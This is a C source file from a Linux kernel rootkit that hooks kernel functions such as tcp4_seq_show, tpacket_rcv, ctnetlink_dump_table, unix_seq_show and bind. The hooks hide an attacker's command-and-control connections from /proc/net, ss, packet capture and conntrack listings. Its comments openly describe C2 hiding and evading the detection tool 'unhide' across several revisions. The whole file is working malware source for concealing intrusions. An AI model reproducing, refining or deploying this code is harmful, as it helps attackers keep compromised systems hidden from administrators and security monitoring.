#include "../include/core.h"
#include "../include/hiding_directory_def.h"
#include "../include/hiding_tcp.h"
#include "../ftrace/hook_helper.h"
#include <linux/unix_diag.h>
#include "../include/audit.h"
#include <net/af_unix.h>
#include <net/inet_hashtables.h>


#ifndef PORT
#define PORT 443
#endif

static asmlinkage long (*orig_tcp4_seq_show)(struct seq_file *seq, void *v);
static asmlinkage long (*orig_tcp6_seq_show)(struct seq_file *seq, void *v);
static asmlinkage long (*orig_udp4_seq_show)(struct seq_file *seq, void *v);
static asmlinkage long (*orig_udp6_seq_show)(struct seq_file *seq, void *v);
static int (*orig_tpacket_rcv)(struct sk_buff *skb, struct net_device *dev,
                                struct packet_type *pt, struct net_device *orig_dev);

static const struct in6_addr ipv6_ip_ = YOUR_SRV_IPv6;
static __be32 cached_ipv4 = 0;

static inline void init_cached_ip(void) {
    if (unlikely(cached_ipv4 == 0))
        cached_ipv4 = in_aton(YOUR_SRV_IP);
}

static inline bool is_hidden_port(u16 port) {
    return (port == PORT);
}

static inline bool is_hidden_ipv4(__be32 addr) {
    init_cached_ip();
    return (addr == cached_ipv4);
}

static inline bool is_hidden_ipv6(const struct in6_addr *addr) {
    return ipv6_addr_equal(addr, &ipv6_ip_);
}

static notrace bool should_hide_sock(struct sock *sk)
{
    struct inet_sock *inet;
    unsigned short sport, dport;
    
    if (!sk)
        return false;
    
    inet = inet_sk(sk);
    if (!inet)
        return false;
    
    init_cached_ip();
    
    sport = ntohs(inet->inet_sport);
    dport = ntohs(inet->inet_dport);
    
    /* v8.5: port-only match hid EVERY 443 socket on the host — mass-hiding
     * inconsistent with bpf_hook's should_hide_socket_port (which requires
     * port AND (C2-IP or ANY-addr)). Align the two layers: a socket is
     * hidden only if the port matches AND the peer is the C2 (or an
     * unbound listener on the hidden port). */
    if (is_hidden_port(sport) || is_hidden_port(dport)) {
        bool peer_is_c2 = false, peer_is_any = false;
        if (sk->sk_family == AF_INET) {
            peer_is_c2 = is_hidden_ipv4(inet->inet_saddr) ||
                         is_hidden_ipv4(inet->inet_daddr);
            /* ANY-addr only hides a LISTENING socket on the hidden port
             * (our C2 listener topology). Established third-party 443
             * flows must stay visible. */
            peer_is_any = (sk->sk_state == TCP_LISTEN) &&
                          (inet->inet_saddr == htonl(INADDR_ANY) ||
                           inet->inet_daddr == htonl(INADDR_ANY));
        } else if (sk->sk_family == AF_INET6) {
            peer_is_c2 = is_hidden_ipv6(&sk->sk_v6_rcv_saddr) ||
                         is_hidden_ipv6(&sk->sk_v6_daddr);
            peer_is_any = (sk->sk_state == TCP_LISTEN) &&
                          (ipv6_addr_any(&sk->sk_v6_rcv_saddr) ||
                           ipv6_addr_any(&sk->sk_v6_daddr));
        }
        if (peer_is_c2 || peer_is_any)
            return true;
    }
    if (sk->sk_family == AF_INET) {
        if (is_hidden_ipv4(inet->inet_saddr) || is_hidden_ipv4(inet->inet_daddr))
            return true;
    }

    if (sk->sk_family == AF_INET6) {
        if (is_hidden_ipv6(&sk->sk_v6_rcv_saddr) || is_hidden_ipv6(&sk->sk_v6_daddr))
            return true;
    }

    /* v8.11 (F14): match by dynamic C2 IP:port stored at trigger time.
     * Covers ESTABLISHED transitions from softirq context where current->pid
     * is not the C2 process and PID-based BPF hooks miss the event. */
    if (sk->sk_family == AF_INET) {
        u32 c2addr = READ_ONCE(nch_c2_daddr);
        u16 c2port = READ_ONCE(nch_c2_dport);
        if (c2addr && c2port &&
            (inet->inet_daddr == c2addr || inet->inet_saddr == c2addr) &&
            (inet->inet_dport == c2port || inet->inet_sport == c2port))
            return true;
    }

    /* sk_mark set by trace.c:on_inet_sock_state at ESTABLISHED/CLOSE — fast path */
    if (READ_ONCE(sk->sk_mark) == NCH_SK_MARK)
        return true;

    return false;
}

static notrace asmlinkage long hooked_tcp4_seq_show(struct seq_file *seq, void *v)
{
    struct sock *sk = v;
    
    if (v == SEQ_START_TOKEN || sk == (void *)1)
        return orig_tcp4_seq_show(seq, v);
    
    if (unlikely(!sk || (unsigned long)sk < PAGE_SIZE))
        return orig_tcp4_seq_show(seq, v);
    
    if (should_hide_sock(sk))
        return 0;
    
    return orig_tcp4_seq_show(seq, v);
}

static notrace asmlinkage long hooked_tcp6_seq_show(struct seq_file *seq, void *v)
{
    struct sock *sk = v;
    
    if (v == SEQ_START_TOKEN || sk == (void *)1)
        return orig_tcp6_seq_show(seq, v);
    
    if (unlikely(!sk || (unsigned long)sk < PAGE_SIZE))
        return orig_tcp6_seq_show(seq, v);
    
    if (should_hide_sock(sk))
        return 0;
    
    return orig_tcp6_seq_show(seq, v);
}

static notrace asmlinkage long hooked_udp4_seq_show(struct seq_file *seq, void *v)
{
    struct sock *sk = v;
    
    if (v == SEQ_START_TOKEN || sk == (void *)1)
        return orig_udp4_seq_show(seq, v);
    
    if (unlikely(!sk || (unsigned long)sk < PAGE_SIZE))
        return orig_udp4_seq_show(seq, v);
    
    if (should_hide_sock(sk))
        return 0;
    
    return orig_udp4_seq_show(seq, v);
}

static notrace asmlinkage long hooked_udp6_seq_show(struct seq_file *seq, void *v)
{
    struct sock *sk = v;
    
    if (v == SEQ_START_TOKEN || sk == (void *)1)
        return orig_udp6_seq_show(seq, v);
    
    if (unlikely(!sk || (unsigned long)sk < PAGE_SIZE))
        return orig_udp6_seq_show(seq, v);
    
    if (should_hide_sock(sk))
        return 0;
    
    return orig_udp6_seq_show(seq, v);
}

static notrace int hooked_tpacket_rcv(struct sk_buff *skb, struct net_device *dev,
                                       struct packet_type *pt, struct net_device *orig_dev)
{
    struct iphdr *iph;
    struct ipv6hdr *ip6h;
    struct tcphdr *tcph;
    struct udphdr *udph;
    unsigned int hdr_len;
    
    if (unlikely(!skb || !dev || !orig_tpacket_rcv))
        goto out;
    
    
    if (skb_is_nonlinear(skb)) {
        if (in_irq() || skb_shared(skb))
            goto out;
        if (skb_linearize(skb))
            goto out;
    }
    
    if (skb->protocol == htons(ETH_P_IP)) {
        if (skb->len < sizeof(struct iphdr))
            goto out;
        
        iph = ip_hdr(skb);
        
        if (is_hidden_ipv4(iph->daddr) || is_hidden_ipv4(iph->saddr))
            return NET_RX_DROP;
        
        hdr_len = iph->ihl * 4;
        
        if (iph->protocol == IPPROTO_TCP) {
            if (hdr_len < sizeof(struct iphdr) || 
                skb->len < hdr_len + sizeof(struct tcphdr))
                goto out;
            
            tcph = (struct tcphdr *)((u8 *)iph + hdr_len);
            
            if (is_hidden_port(ntohs(tcph->dest)) || is_hidden_port(ntohs(tcph->source)))
                return NET_RX_DROP;
        }
        
        else if (iph->protocol == IPPROTO_UDP) {
            if (hdr_len < sizeof(struct iphdr) || 
                skb->len < hdr_len + sizeof(struct udphdr))
                goto out;
            
            udph = (struct udphdr *)((u8 *)iph + hdr_len);
            
            if (is_hidden_port(ntohs(udph->dest)) || is_hidden_port(ntohs(udph->source)))
                return NET_RX_DROP;
        }
    }
    
    else if (skb->protocol == htons(ETH_P_IPV6)) {
        if (skb->len < sizeof(struct ipv6hdr))
            goto out;
        
        ip6h = ipv6_hdr(skb);
        
        if (is_hidden_ipv6(&ip6h->daddr) || is_hidden_ipv6(&ip6h->saddr))
            return NET_RX_DROP;
        
        if (ip6h->nexthdr == IPPROTO_TCP) {
            if (skb->len < sizeof(struct ipv6hdr) + sizeof(struct tcphdr))
                goto out;
            
            tcph = (struct tcphdr *)((u8 *)ip6h + sizeof(*ip6h));
            
            if (is_hidden_port(ntohs(tcph->dest)) || is_hidden_port(ntohs(tcph->source)))
                return NET_RX_DROP;
        }
        
        else if (ip6h->nexthdr == IPPROTO_UDP) {
            if (skb->len < sizeof(struct ipv6hdr) + sizeof(struct udphdr))
                goto out;
            
            udph = (struct udphdr *)((u8 *)ip6h + sizeof(*ip6h));
            
            if (is_hidden_port(ntohs(udph->dest)) || is_hidden_port(ntohs(udph->source)))
                return NET_RX_DROP;
        }
    }

out:
    return orig_tpacket_rcv(skb, dev, pt, orig_dev);
}

static notrace bool should_hide_inet_diag(struct inet_diag_msg *diag)
{
    u16 sport, dport;
    
    if (!diag)
        return false;
    
    sport = ntohs(diag->id.idiag_sport);
    dport = ntohs(diag->id.idiag_dport);
    
    if (is_hidden_port(sport) || is_hidden_port(dport))
        return true;
    
    if (diag->idiag_family == AF_INET) {
        if (is_hidden_ipv4(diag->id.idiag_src[0]) || 
            is_hidden_ipv4(diag->id.idiag_dst[0]))
            return true;
    }
    
    else if (diag->idiag_family == AF_INET6) {
        struct in6_addr *src = (struct in6_addr *)diag->id.idiag_src;
        struct in6_addr *dst = (struct in6_addr *)diag->id.idiag_dst;
        if (is_hidden_ipv6(src) || is_hidden_ipv6(dst))
            return true;
    }
    
    return false;
}

notrace long filter_sock_diag_messages(unsigned char *buf, long len)
{
    bool hide;
    __u8 family;
    struct nlmsghdr *nlh;
    struct inet_diag_msg *diag_msg;
    unsigned char *pos = buf;
    unsigned char *out_pos = buf;
    long remaining = len;
    long new_len = 0;
    bool any_filtered = false;
    
    if (len <= 0 || len > 131072)
        return len;
    
    while (remaining >= sizeof(struct nlmsghdr)) {
        nlh = (struct nlmsghdr *)pos;
        
        if (!NLMSG_OK(nlh, remaining))
            break;
        
        if (nlh->nlmsg_len < sizeof(struct nlmsghdr))
            break;
        
        if (nlh->nlmsg_type == NLMSG_DONE || nlh->nlmsg_type == NLMSG_ERROR) {
            if (out_pos != pos)
                memmove(out_pos, pos, NLMSG_ALIGN(nlh->nlmsg_len));
            out_pos += NLMSG_ALIGN(nlh->nlmsg_len);
            new_len += NLMSG_ALIGN(nlh->nlmsg_len);
            break;
        }
        
        hide = false;
        if (nlh->nlmsg_type == SOCK_DIAG_BY_FAMILY) {
            family = *((__u8 *)NLMSG_DATA(nlh));

            if (family == AF_INET || family == AF_INET6) {
                diag_msg = NLMSG_DATA(nlh);
                if (should_hide_inet_diag(diag_msg)) {
                    hide = true;
                    any_filtered = true;
                }
            } else if (family == AF_UNIX) {
                struct unix_diag_msg *udm = NLMSG_DATA(nlh);
                if (udm->udiag_ino && is_inode_hidden(udm->udiag_ino)) {
                    hide = true;
                    any_filtered = true;
                }
            }
        }
        
        if (!hide) {
            if (out_pos != pos)
                memmove(out_pos, pos, NLMSG_ALIGN(nlh->nlmsg_len));
            out_pos += NLMSG_ALIGN(nlh->nlmsg_len);
            new_len += NLMSG_ALIGN(nlh->nlmsg_len);
        }
        
        pos += NLMSG_ALIGN(nlh->nlmsg_len);
        remaining -= NLMSG_ALIGN(nlh->nlmsg_len);
    }
    
    if (any_filtered && new_len == 0) {
        struct nlmsghdr *done_msg = (struct nlmsghdr *)buf;
        done_msg->nlmsg_len = NLMSG_LENGTH(0);
        done_msg->nlmsg_type = NLMSG_DONE;
        done_msg->nlmsg_flags = NLM_F_MULTI;
        done_msg->nlmsg_seq = 0;
        done_msg->nlmsg_pid = 0;
        return done_msg->nlmsg_len;
    }
    
    return new_len;
}

notrace long filter_conntrack_messages(unsigned char *buf, long len)
{
    struct nlmsghdr *nlh;
    unsigned char *pos = buf;
    unsigned char *out_pos = buf;
    long remaining = len;
    long new_len = 0;
    bool any_filtered = false;
    unsigned char *ip_bytes = (unsigned char *)&cached_ipv4;
    
    init_cached_ip();
    
    if (len <= 0 || len > 131072)
        return len;
    
    while (remaining >= sizeof(struct nlmsghdr)) {
        nlh = (struct nlmsghdr *)pos;
        
        if (!NLMSG_OK(nlh, remaining))
            break;
        
        if (nlh->nlmsg_len < sizeof(struct nlmsghdr))
            break;
        
        if (nlh->nlmsg_type == NLMSG_DONE || nlh->nlmsg_type == NLMSG_ERROR) {
            if (out_pos != pos)
                memmove(out_pos, pos, NLMSG_ALIGN(nlh->nlmsg_len));
            out_pos += NLMSG_ALIGN(nlh->nlmsg_len);
            new_len += NLMSG_ALIGN(nlh->nlmsg_len);
            break;
        }
        
        bool hide = false;
        if ((nlh->nlmsg_type >> 8) == NFNL_SUBSYS_CTNETLINK) {
            unsigned char *search_pos = (unsigned char *)nlh;
            unsigned int search_len = nlh->nlmsg_len;
            unsigned int i;
            
            for (i = 0; i <= search_len - 4; i++) {
                if (memcmp(search_pos + i, ip_bytes, 4) == 0) {
                    hide = true;
                    any_filtered = true;
                    break;
                }
            }
            /* v6.19: C2_IP is frequently 127.0.0.1, which never appears in
             * conntrack (loopback is not tracked). Also match the hidden
             * port so the C2 flow is dropped from `conntrack -L`. */
            if (!hide) {
                u8 p_hi = (u8)(PORT >> 8), p_lo = (u8)(PORT & 0xff);
                for (i = 0; i + 1 < search_len; i++) {
                    if (search_pos[i] == p_hi && search_pos[i + 1] == p_lo) {
                        hide = true;
                        any_filtered = true;
                        break;
                    }
                }
            }
        }
        
        if (!hide) {
            if (out_pos != pos)
                memmove(out_pos, pos, NLMSG_ALIGN(nlh->nlmsg_len));
            out_pos += NLMSG_ALIGN(nlh->nlmsg_len);
            new_len += NLMSG_ALIGN(nlh->nlmsg_len);
        }
        
        pos += NLMSG_ALIGN(nlh->nlmsg_len);
        remaining -= NLMSG_ALIGN(nlh->nlmsg_len);
    }
    
    if (any_filtered && new_len == 0) {
        struct nlmsghdr *done_msg = (struct nlmsghdr *)buf;
        done_msg->nlmsg_len = NLMSG_LENGTH(0);
        done_msg->nlmsg_type = NLMSG_DONE;
        done_msg->nlmsg_flags = NLM_F_MULTI;
        done_msg->nlmsg_seq = 0;
        done_msg->nlmsg_pid = 0;
        return done_msg->nlmsg_len;
    }
    
    return new_len;
}

notrace long tcp_hiding_filter_netlink(int protocol, unsigned char *buf, long len)
{
    if (protocol == NETLINK_SOCK_DIAG)
        return filter_sock_diag_messages(buf, len);
    else if (protocol == NETLINK_NETFILTER)
        return filter_conntrack_messages(buf, len);
    
    return len;
}

EXPORT_SYMBOL(tcp_hiding_filter_netlink);

/* v6.15 (critic finding): conntrack -L was unfiltered. The dump callback
 * is ctnetlink_dump_table(skb, cb) (returns bytes added to skb, error if
 * <0) — 6.8 has no ctnetlink_dump_entries. Post-filter the skb it built. */
static int (*orig_ctnetlink_dump_table)(struct sk_buff *skb,
                                        struct netlink_callback *cb);

static notrace int hooked_ctnetlink_dump_table(struct sk_buff *skb,
                                               struct netlink_callback *cb)
{
    int ret = orig_ctnetlink_dump_table(skb, cb);
    long new_len;

    if (ret > 0 && skb && skb->data) {
        new_len = filter_conntrack_messages(skb->data, ret);
        if (new_len > 0 && new_len < ret)
            skb_trim(skb, (unsigned int)new_len);
    }
    return ret;
}

/* v6.2x (critic finding): "blocks new binds on hidden port" was claimed
 * but never implemented. Do it for real: deny bind() on the hidden port
 * so the port looks permanently occupied by something invisible. */
static asmlinkage long (*orig_inet_bind)(const struct pt_regs *);

/* v8.4 (unhide fix): is any TCP socket actually bound to @port?
 * Walks the kernel's bind hash (bhash — keyed by local port, stable
 * struct across 4.x-6.x) directly, immune to our own /proc/net/tcp
 * hiding. inet_hashinfo is not exported; resolve via kallsyms.
 * Returns true only when a real socket holds the port (C2 live). */
static struct inet_hashinfo *nch_inet_hashinfo;

static notrace bool nch_port_in_use(unsigned short port)
{
    struct inet_bind_bucket *tb;
    struct hlist_node *node;
    int i;

    if (!nch_inet_hashinfo)
        nch_inet_hashinfo = (struct inet_hashinfo *)
            resolve_sym("inet_hashinfo");
    if (!nch_inet_hashinfo || !nch_inet_hashinfo->bhash)
        return false; /* can't verify — don't block */

    /* bhash is keyed by local port num; INET_BIND_HASH_SIZE or
     * bhash_size depending on kernel — walk all buckets. */
    for (i = 0; i < (int)nch_inet_hashinfo->bhash_size; i++) {
        spin_lock_bh(&nch_inet_hashinfo->bhash[i].lock);
        hlist_for_each_entry(tb, &nch_inet_hashinfo->bhash[i].chain, node) {
            if (tb->port == port) {
                spin_unlock_bh(&nch_inet_hashinfo->bhash[i].lock);
                return true;
            }
        }
        spin_unlock_bh(&nch_inet_hashinfo->bhash[i].lock);
    }
    return false;
}
notrace noinline
static asmlinkage long hooked_inet_bind(const struct pt_regs *regs)
{
    struct sockaddr __user *uaddr = (struct sockaddr __user *)regs->si;
    int addrlen = (int)regs->dx;

    if (!uaddr || addrlen < (int)sizeof(unsigned short))
        return orig_inet_bind(regs);

    /* HARDENED_USERCOPY: heap-allocate all sockaddr copies — stack
     * buffers in ftrace-hooked frames fail the object-size check on
     * Ubuntu 5.4/5.15. Single allocation covers the largest family. */
    {
        struct sockaddr_in6 *sa = kmalloc(sizeof(*sa), GFP_KERNEL);
        if (!sa)
            return orig_inet_bind(regs);

        if (copy_from_user(sa, uaddr, sizeof(sa->sin6_family)) != 0) {
            kfree(sa);
            return orig_inet_bind(regs);
        }

        /* v6.3x (critic): IPv6 was missed, so [::]:443 still bound and
         * the v4/v6 results disagreed. Cover both families. */
        /* v8.4 (unhide detection fix): only return EADDRINUSE when the
         * port is ACTUALLY held by a hidden socket. The old unconditional
         * block was itself the detection signal — unhide's bind-probe
         * sees "bind fails but ss shows nothing" = hidden port.
         * Walk the listening sockets to check if our C2 is connected;
         * if nothing holds the port, let the bind through. */
        if (sa->sin6_family == AF_INET && addrlen >= (int)sizeof(struct sockaddr_in)) {
            if (copy_from_user(sa, uaddr, sizeof(struct sockaddr_in)) == 0 &&
                ntohs(((struct sockaddr_in *)sa)->sin_port) == PORT &&
                nch_port_in_use(PORT)) {
                kfree(sa);
                return -EADDRINUSE;
            }
        } else if (sa->sin6_family == AF_INET6 && addrlen >= (int)sizeof(struct sockaddr_in6)) {
            if (copy_from_user(sa, uaddr, sizeof(*sa)) == 0 &&
                ntohs(sa->sin6_port) == PORT &&
                nch_port_in_use(PORT)) {
                kfree(sa);
                return -EADDRINUSE;
            }
        }
        kfree(sa);
    }
    return orig_inet_bind(regs);
}

/* v6.2x (critic F5.1): AF_UNIX was unhooked, so C2 sockets over unix
 * sockets showed up in `ss -x`. unix_seq_show receives struct unix_sock*;
 * hide when the bound path or the peer path matches a hidden pattern. */
static asmlinkage long (*orig_unix_seq_show)(struct seq_file *seq, void *v);

static notrace bool unix_sock_is_hidden(struct sock *sk)
{
    struct unix_sock *u;
    int i;

    if (!sk)
        return false;
    u = unix_sk(sk);
    if (u->addr && u->addr->name && u->addr->name->sun_path[0]) {
        for (i = 0; nch_patterns[i] != NULL; i++)
            if (strstr(u->addr->name->sun_path, nch_patterns[i]))
                return true;
    }
    if (u->peer) {
        struct unix_sock *p = unix_sk(u->peer);
        if (p->addr && p->addr->name && p->addr->name->sun_path[0]) {
            for (i = 0; nch_patterns[i] != NULL; i++)
                if (strstr(p->addr->name->sun_path, nch_patterns[i]))
                    return true;
        }
    }
    return false;
}

static notrace asmlinkage long hooked_unix_seq_show(struct seq_file *seq, void *v)
{
    struct sock *sk = v;

    if (v == SEQ_START_TOKEN || !sk || (unsigned long)sk < PAGE_SIZE)
        return orig_unix_seq_show(seq, v);
    if (unix_sock_is_hidden(sk))
        return 0;
    return orig_unix_seq_show(seq, v);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("tcp4_seq_show", hooked_tcp4_seq_show, &orig_tcp4_seq_show),
    HOOK("tcp6_seq_show", hooked_tcp6_seq_show, &orig_tcp6_seq_show),
    HOOK("udp4_seq_show", hooked_udp4_seq_show, &orig_udp4_seq_show),
    HOOK("udp6_seq_show", hooked_udp6_seq_show, &orig_udp6_seq_show),
    HOOK("tpacket_rcv", hooked_tpacket_rcv, &orig_tpacket_rcv),
    HOOK("ctnetlink_dump_table", hooked_ctnetlink_dump_table,
                                    &orig_ctnetlink_dump_table),
    HOOK("__x64_sys_bind", hooked_inet_bind, &orig_inet_bind),
    HOOK("unix_seq_show", hooked_unix_seq_show, &orig_unix_seq_show),
};
#else
/* v8.8 (N1): <4.17 kprobe NCH_KPRE backend.
 *
 * tcp4/6_seq_show, udp4/6_seq_show take (struct seq_file *seq, void *v)
 * — regs->di=seq, regs->si=v. The 'v' parameter is either
 * SEQ_START_TOKEN (1UL) or a 'struct sock *'. If the sock matches our
 * C2 connection, skip the entry (NCH_HIDE_ZERO → caller sees 0
 * = "entry written, continue" → proc/net/tcp never emits the line).
 *
 * No sleeping, no user-space copies — only struct-field reads on a
 * kernel sock pointer already reference-counted by the seq_file walk.
 * Safe from INT3/kprobe pre_handler context (preempt disabled).
 */
static int hook_tcp4_seq_show_kp(struct pt_regs *regs)
{
    void *v = (void *)regs->si;
    struct sock *sk = v;
    if (!v || v == SEQ_START_TOKEN || (unsigned long)v == 1UL ||
        (unsigned long)v < PAGE_SIZE)
        return 0;
    return should_hide_sock(sk) ? NCH_HIDE_ZERO : 0;
}

static int hook_tcp6_seq_show_kp(struct pt_regs *regs)
{
    void *v = (void *)regs->si;
    struct sock *sk = v;
    if (!v || v == SEQ_START_TOKEN || (unsigned long)v == 1UL ||
        (unsigned long)v < PAGE_SIZE)
        return 0;
    return should_hide_sock(sk) ? NCH_HIDE_ZERO : 0;
}

static int hook_udp4_seq_show_kp(struct pt_regs *regs)
{
    void *v = (void *)regs->si;
    struct sock *sk = v;
    if (!v || v == SEQ_START_TOKEN || (unsigned long)v == 1UL ||
        (unsigned long)v < PAGE_SIZE)
        return 0;
    return should_hide_sock(sk) ? NCH_HIDE_ZERO : 0;
}

static int hook_udp6_seq_show_kp(struct pt_regs *regs)
{
    void *v = (void *)regs->si;
    struct sock *sk = v;
    if (!v || v == SEQ_START_TOKEN || (unsigned long)v == 1UL ||
        (unsigned long)v < PAGE_SIZE)
        return 0;
    return should_hide_sock(sk) ? NCH_HIDE_ZERO : 0;
}

static struct ftrace_hook hooks[] = {
    HOOK("tcp4_seq_show", hook_tcp4_seq_show_kp, NULL),
    HOOK("tcp6_seq_show", hook_tcp6_seq_show_kp, NULL),
    HOOK("udp4_seq_show", hook_udp4_seq_show_kp, NULL),
    HOOK("udp6_seq_show", hook_udp6_seq_show_kp, NULL),
};
#endif

notrace int hiding_tcp_init(void)
{
    init_cached_ip();
    
    /* Optional: symbol coverage differs per kernel (6.1 lacks
     * ctnetlink_dump_table, 6.4+ lacks tcp4_seq_show). Partial install is
     * fine — the rest of the toolkit must still come up. */
    fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
    return 0;
}

notrace void hiding_tcp_exit(void)
{
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
